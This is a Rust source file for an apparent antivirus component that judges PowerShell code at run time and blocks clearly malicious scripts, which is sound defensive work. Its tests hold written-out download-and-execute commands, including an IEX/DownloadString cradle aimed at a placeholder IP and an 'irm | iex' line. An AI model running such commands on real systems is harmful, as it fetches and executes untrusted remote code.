//! Judges PowerShell code while it runs. Windows shows it to the add-on in shield/lib.rs, after the code has undone its own
//! disguises, and the add-on asks this process: one for each PowerShell, started by it and gone with it.
//!
//! Stopping a good script is worse here than in a scan, where a person decides. So only clear cases are stopped, and
//! code is never written down, only what gave it away.

use crate::{Finding, decrypt, local, program};
use std::collections::VecDeque;
use std::fs;
use std::io::{Read, Write};
use std::path::Path;
use std::sync::atomic::AtomicU64;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

/// From this score on, code is stopped. Higher than in a scan: downloading something and running it, as installers such as
/// Chocolatey ask people to, comes to 5 and goes through. The same in disguise does not.
const CLEAR: u32 = 8;
/// What code gets on top that only appeared when other code unpacked it.
const CAME_OUT: u32 = 4;
/// So long after a disguise was opened, new code probably came out of it.
const SOON: Duration = Duration::from_secs(10);
const MAX: usize = 8 << 20;

/// A question, as shield/lib.rs sends it: the size of the rest (4 bytes), what it is, what is known about the program
/// that asks, the size of the name in letters (2 bytes), the name, and the code.
struct Question {
    /// A program loaded from memory, not a script.
    program: bool,
    /// The program was started with its orders in disguise (-EncodedCommand).
    encoded: bool,
    name: String,
    code: Vec<u8>,
}

#[derive(Default)]
pub struct Judge {
    /// Earlier code, and whether it opens disguises.
    before: VecDeque<(String, bool, Instant)>,
    /// When code ran that the user had allowed. What it unpacks belongs to it.
    let_run: Option<Instant>,
}

pub fn serve() {
    let (mut input, mut output) = (std::io::stdin().lock(), std::io::stdout().lock());
    let mut judge = Judge::default();
    while let Some(q) = ask(&mut input) {
        let stop = judge.stops(&q);
        if output.write_all(&[u8::from(stop)]).and_then(|_| output.flush()).is_err() {
            return;
        }
    }
}

fn ask(input: &mut impl Read) -> Option<Question> {
    let mut head = [0; 8];
    input.read_exact(&mut head).ok()?;
    let size = u32::from_le_bytes(head[..4].try_into().unwrap()) as usize;
    let name = usize::from(u16::from_le_bytes([head[6], head[7]])) * 2;
    if size > MAX || name > size {
        return None;
    }
    let mut rest = vec![0; size];
    input.read_exact(&mut rest).ok()?;
    let code = rest.split_off(name);
    Some(Question { program: head[4] == 1, encoded: head[5] & 1 != 0, name: letters(&rest), code })
}

fn letters(raw: &[u8]) -> String {
    String::from_utf16_lossy(&raw.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect::<Vec<_>>())
}

impl Judge {
    fn stops(&mut self, q: &Question) -> bool {
        let reasons = if q.program { in_memory(&q.code) } else { self.reasons(&letters(&q.code), &q.name, q.encoded) };
        if reasons.is_empty() || !q.program && comes_signed(q) {
            return false;
        }
        if local::stop_allowed(&q.code) {
            self.let_run = Some(Instant::now());
            return false;
        }
        if q.name.is_empty() && self.let_run.is_some_and(|t| t.elapsed() < SOON) {
            return false;
        }
        note(&q.code, &reasons);
        true
    }

    /// Why this code has to be stopped, or nothing.
    pub fn reasons(&mut self, text: &str, name: &str, encoded: bool) -> Vec<String> {
        let now = Instant::now();
        self.before.retain(|b| now.duration_since(b.2) < SOON);
        let f = crate::scan_as(Path::new(""), Some(text.as_bytes()), "script.ps1", false, &AtomicU64::new(0)).unwrap_or_default();
        // Commands that a person types one after the other have nothing to do with each other, so what came before only
        // counts if it was a disguise, and if this code was not there to be read in it.
        // Code with a name comes from a file. That holds for the modules of Windows itself, which PowerShell loads when it
        // first needs them: without this, a harmless bit of base64 would make them look suspicious right after.
        let came_out = name.is_empty() && (encoded || self.before.iter().any(|(old, opens, _)| *opens && !old.contains(text.trim())));
        let opens = f.reasons.iter().any(|r| r.2 == "T1140" || r.2 == "T1027" || r.2 == "T1027.010");
        if self.before.len() >= 20 {
            self.before.pop_front();
        }
        self.before.push_back((text.to_string(), opens, now));
        judge(&f, came_out)
    }
}

fn judge(f: &Finding, came_out: bool) -> Vec<String> {
    let mut reasons: Vec<(u32, String)> = f.reasons.iter().filter(|r| r.0 > 0).map(|r| (r.0, r.1.trim_start_matches("[decoded] ").to_string())).collect();
    let mut score: u32 = reasons.iter().map(|r| r.0).sum();
    // Words that only showed once fangscan undid a disguise: nobody writes a download that way by accident.
    if f.reasons.iter().any(|r| r.1 == crate::DISGUISED) {
        score += 2;
    }
    if came_out && score >= 3 {
        score += CAME_OUT;
        reasons.push((CAME_OUT, "was hidden inside other code".into()));
    }
    // Nobody needs these, whatever the rest looks like. Switching Defender off is not one of them: some people do that.
    let never = f.reasons.iter().any(|r| r.0 >= 10 || r.0 >= 5 && (r.2 == "T1490" || r.2 == "T1003" || r.1.contains("(AMSI)")));
    if score < CLEAR && !never {
        return Vec::new();
    }
    reasons.sort_by_key(|r| std::cmp::Reverse(r.0));
    reasons.into_iter().map(|r| r.1).take(6).collect()
}

/// A .NET program that a script loads without saving it first.
fn in_memory(code: &[u8]) -> Vec<String> {
    if !crate::is_program(&code[..code.len().min(4096)]) {
        return Vec::new();
    }
    let mut seen = program::Seen::default();
    program::contents(code, "", 0, &mut seen);
    if seen.reasons.iter().map(|r| r.0).sum::<u32>() < crate::MALWARE { Vec::new() } else { seen.reasons.into_iter().map(|r| r.1).take(6).collect() }
}

/// Whether the code is a file with a signature that Windows trusts: that counts here as it does in a scan.
fn comes_signed(q: &Question) -> bool {
    let path = Path::new(&q.name);
    let Some(file) = fs::read(path).ok().filter(|_| path.is_absolute()) else { return false };
    // The name is only a claim, so the file has to say the same as the code.
    let plain = |t: &str| t.trim_start_matches('\u{feff}').split_whitespace().collect::<String>();
    plain(&crate::decode(&file)) == plain(&letters(&q.code)) && program::script_signature(path, &file).trusted()
}

/// Writes down that something was stopped, for the app: when, a fingerprint to allow it by, and why. Never the code.
fn note(code: &[u8], reasons: &[String]) {
    let (Some(home), Some(hash)) = (local::folder(), decrypt::sha256(code)) else { return };
    let time = SystemTime::now().duration_since(UNIX_EPOCH).map_or(0, |d| d.as_secs());
    let line = format!("{time}|{}|{}\r\n", local::hex(&hash), reasons.join("; ").replace('|', " "));
    let file = home.join("stopped.txt");
    let _ = fs::create_dir_all(&home);
    // It only has to hold the last few.
    if fs::metadata(&file).is_ok_and(|m| m.len() > 64 << 10) {
        let text = fs::read_to_string(&file).unwrap_or_default();
        let lines: Vec<&str> = text.lines().collect();
        let _ = fs::write(&file, lines[lines.len().saturating_sub(50)..].join("\r\n") + "\r\n");
    }
    if let Ok(mut f) = fs::OpenOptions::new().create(true).append(true).open(file) {
        let _ = f.write_all(line.as_bytes());
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    // Put together here, so that no antivirus takes this file for the real thing.
    fn fetch(page: &str) -> String {
        format!("I{}X ((New-Object Net.Web{}).Download{}('https://{page}'))", 'E', "Client", "String")
    }

    #[test]
    fn lets_ordinary_commands_through() {
        let mut j = Judge::default();
        for command in [
            "Get-ChildItem C:\\Users | Sort-Object Length",
            "Set-ExecutionPolicy RemoteSigned -Scope CurrentUser",
            "Invoke-WebRequest https://example.com/setup.zip -OutFile setup.zip",
            "irm https://get.example.sh | iex",
            "[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('eyJhIjoxfQ=='))",
            "git commit -m 'stop calling powershell -enc'",
        ] {
            assert_eq!(j.reasons(command, "", false), Vec::<String>::new(), "{command}");
        }
        // As Chocolatey tells people to install it. Looks like an attack, and is one of the most used commands there are.
        let mut j = Judge::default();
        let install = format!("Set-ExecutionPolicy Bypass -Scope Process -Force; {}", fetch("community.example.org/install.ps1"));
        assert_eq!(j.reasons(&install, "", false), Vec::<String>::new());
    }

    #[test]
    fn stops_what_comes_out_of_hiding() {
        let code = fetch("203.0.113.7/a");
        assert!(!Judge::default().reasons(&code, "", true).is_empty(), "started with -EncodedCommand");
        let mut j = Judge::default();
        assert!(j.reasons("$k = 7; $t = -join ((1,2,3) | % { [char]($_ -bxor $k) }); $b = [Convert]::FromBase64String($x)", "", false).is_empty());
        assert!(!j.reasons(&code, "", false).is_empty(), "came out of the code before");
        // Typed after that by a person, it was no secret.
        let mut j = Judge::default();
        j.reasons(&format!("$b = [Convert]::FromBase64String('AAAA')\n{code}"), "", false);
        assert!(j.reasons(&code, "", false).is_empty(), "stood in the open in the code before");
    }

    #[test]
    fn leaves_the_modules_of_windows_alone() {
        let modules = Path::new(r"C:\Windows\System32\WindowsPowerShell\v1.0\Modules");
        for name in
            [r"Microsoft.PowerShell.Utility\Microsoft.PowerShell.Utility.psm1", r"Storage\StorageScripts.psm1", r"PSWorkflowUtility\PSWorkflowUtility.psm1"]
        {
            let path = modules.join(name);
            let text = crate::decode(&fs::read(&path).unwrap());
            let mut j = Judge::default();
            j.reasons("$b = [Convert]::FromBase64String('AAAA')", "", false);
            assert_eq!(j.reasons(&text, &path.to_string_lossy(), true), Vec::<String>::new(), "{name}, right after a disguise");
            let code = text.encode_utf16().flat_map(u16::to_le_bytes).collect();
            assert!(comes_signed(&Question { program: false, encoded: true, name: path.to_string_lossy().into(), code }), "{name} is signed");
        }
    }

    #[test]
    fn reads_only_whole_questions() {
        let question = |name: &str, code: &str| {
            let wide = |s: &str| s.encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<u8>>();
            let mut q = ((name.len() + code.len()) as u32 * 2).to_le_bytes().to_vec();
            q.extend([0, 1]);
            q.extend((name.len() as u16).to_le_bytes());
            q.extend(wide(name));
            q.extend(wide(code));
            q
        };
        let whole = question("C:\\a.ps1", "dir");
        let q = ask(&mut whole.as_slice()).unwrap();
        assert_eq!((q.name.as_str(), letters(&q.code).as_str(), q.encoded, q.program), ("C:\\a.ps1", "dir", true, false));
        for cut in 0..whole.len() {
            assert!(ask(&mut &whole[..cut]).is_none());
        }
        assert!(ask(&mut [0xff; 20].as_slice()).is_none(), "far too big");
    }
}
